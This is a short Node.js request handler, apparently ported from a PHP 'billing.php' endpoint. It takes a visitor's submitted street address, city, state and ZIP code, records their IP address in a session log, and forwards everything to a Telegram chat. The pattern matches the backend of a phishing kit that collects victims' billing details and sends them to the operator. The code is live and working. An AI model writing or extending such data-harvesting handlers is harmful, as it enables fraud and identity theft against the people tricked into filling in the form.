'use strict';

/**
 * POST /server/api/billing.php  —  was server/api/billing.php
 * Body (form-urlencoded): session_id, address, city, state, zip
 */
const { field, invalid, ok, serverError } = require('../../lib/http');
const { getIPAddress } = require('../../lib/request');
const { now } = require('../../lib/format');
const messages = require('../../lib/messages');
const { telegramMessage } = require('../../lib/telegram');
const sessions = require('../../lib/session-store');

module.exports = async function billing(req, res) {
  try {
    const address = field(req, 'address');
    const city = field(req, 'city');
    const state = field(req, 'state');
    const zip = field(req, 'zip');
    const sessionId = field(req, 'session_id');

    if (!address || !city || !state || !zip) return invalid(res);

    const ip = getIPAddress(req);
    const date = now();

    sessions.addEvent(sessionId, { type: 'billing', ip, zip });

    await telegramMessage(
      messages.billing({ address, city, state, zip, ip, date, req })
    );

    return ok(res, { status: 'success' });
  } catch (err) {
    console.error('[billing]', err);
    return serverError(res);
  }
};
